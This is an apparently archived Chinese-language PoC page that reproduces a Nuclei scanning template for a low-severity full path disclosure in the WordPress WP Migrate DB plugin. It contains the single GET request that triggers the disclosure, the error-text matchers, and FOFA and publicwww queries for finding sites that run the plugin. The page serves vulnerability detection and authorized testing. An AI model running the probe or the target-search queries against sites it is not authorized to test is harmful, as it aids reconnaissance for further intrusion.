---
title: 'wp-migrate-db-fpd: WordPress WP Migrate DB - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress WP Migrate DB
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-migrate-db-fpd.yaml
biupoc_url: https://poc.biu.life/ti/XkpqsY75qV2d01XIFnS8IXV09jBhEDifoSfniT738nBlULcB9ClSdr8XSo60AWRz7bsBIIKRXasCbQu5k5nL6yjpgmUwaMuC0rqhoZgYb-foBjR6kw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-migrate-db-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-wp-migrate-db-full-path-disclosure_28413
- https://cve.imfht.com/poc_detail/fe94fff939a877bf63e23cc94baf26e94fc2b472
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20413752271
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
---

# wp-migrate-db-fpd: WordPress WP Migrate DB - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XkpqsY75qV2d01XIFnS8IXV09jBhEDifoSfniT738nBlULcB9ClSdr8XSo60AWRz7bsBIIKRXasCbQu5k5nL6yjpgmUwaMuC0rqhoZgYb-foBjR6kw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress WP Migrate DB
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

The WP Migrate DB (WP Migrate Lite - WordPress Migration Made Easy) plugin for WordPress was detected to be vulnerable to Full Path Disclosure, allowing unauthenticated attackers to obtain the full application path that could aid other attacks when combined with another vulnerability.

## PoC

```yaml
id: wp-migrate-db-fpd

info:
  name: WordPress WP Migrate DB - Full Path Disclosure
  author: pussycat0x
  severity: low
  description: |
    The WP Migrate DB (WP Migrate Lite - WordPress Migration Made Easy) plugin for WordPress was detected to be vulnerable to Full Path Disclosure, allowing unauthenticated attackers to obtain the full application path that could aid other attacks when combined with another vulnerability.
  reference:
    - https://wordpress.org/plugins/wp-migrate-db/
  metadata:
    max-request: 1
    publicwww-query: "/wp-content/plugins/wp-migrate-db/"
    fofa-query: body="/wp-content/plugins/wp-migrate-db/"
  tags: wordpress,wp,wp-plugin,fpd,wp-migrate-db,wpmdb,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/wp-migrate-db/wp-migrate-db.php"

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error:") || contains_all(body, "Warning:", "failed to open stream")'
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "wp-migrate-db")'
        condition: and
# digest: 4b0a00483046022100cc79cb19645a6b3f8abef342b10081fc1671977ee2be836994cfaf6af5147ff10221008f50a1019e7c794fbec1aa0537ca3c0f1a259fb8ac6092cdeed1b01d800b84fc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-migrate-db-fpd-wordpress-wp-migrate-db-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-migrate-db-fpd-wordpress-wp-migrate-db-full-path-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-migrate-db-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-wp-migrate-db-full-path-disclosure_28413
- https://cve.imfht.com/poc_detail/fe94fff939a877bf63e23cc94baf26e94fc2b472
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20413752271
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
